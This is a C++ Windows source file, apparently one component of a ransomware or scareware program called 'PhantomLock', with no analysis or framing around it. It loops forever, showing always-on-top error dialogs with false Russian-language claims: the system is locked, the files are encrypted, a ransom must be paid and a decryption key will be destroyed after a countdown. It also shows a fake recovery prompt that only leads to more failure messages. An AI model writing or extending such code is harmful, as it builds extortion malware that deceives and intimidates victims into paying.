#include "popup_spammer.h"
#include <windows.h>
#include <string>
#include <vector>

static const std::vector<const wchar_t*> messages = {
    L"Система заблокирована. Заплатите выкуп!",
    L"Ваши данные зашифрованы. Ключ будет уничтожен через 03:00.",
    L"PhantomLock активирован. Попытка выхода будет заблокирована.",
    L"Ошибка безопасности: мониторинг обнаружен.",
    L"Точка восстановления недоступна. Восстановление невозможно.",
};

void StartPopupSpammer() {
    int count = 0;
    while (true) {
        Sleep((rand() % 4 + 5) * 1000);
        const wchar_t* text = messages[rand() % messages.size()];
        int res = MessageBoxW(nullptr, text, L"PhantomLock", MB_OK | MB_ICONERROR | MB_TOPMOST);
        count++;
        if (count % 7 == 0) {
            int choice = MessageBoxW(nullptr, L"Восстановить систему?", L"PhantomLock Recovery", MB_YESNO | MB_ICONQUESTION | MB_TOPMOST);
            if (choice == IDYES) {
                MessageBoxW(nullptr, L"Сбой: ключ не найден.", L"Ошибка", MB_OK | MB_ICONSTOP | MB_TOPMOST);
                for (int i = 0; i < 3; i++) {
                    MessageBoxW(nullptr, L"Повторная проверка системы...", L"PhantomLock", MB_OK | MB_ICONWARNING | MB_TOPMOST);
                }
            }
        }
    }
}
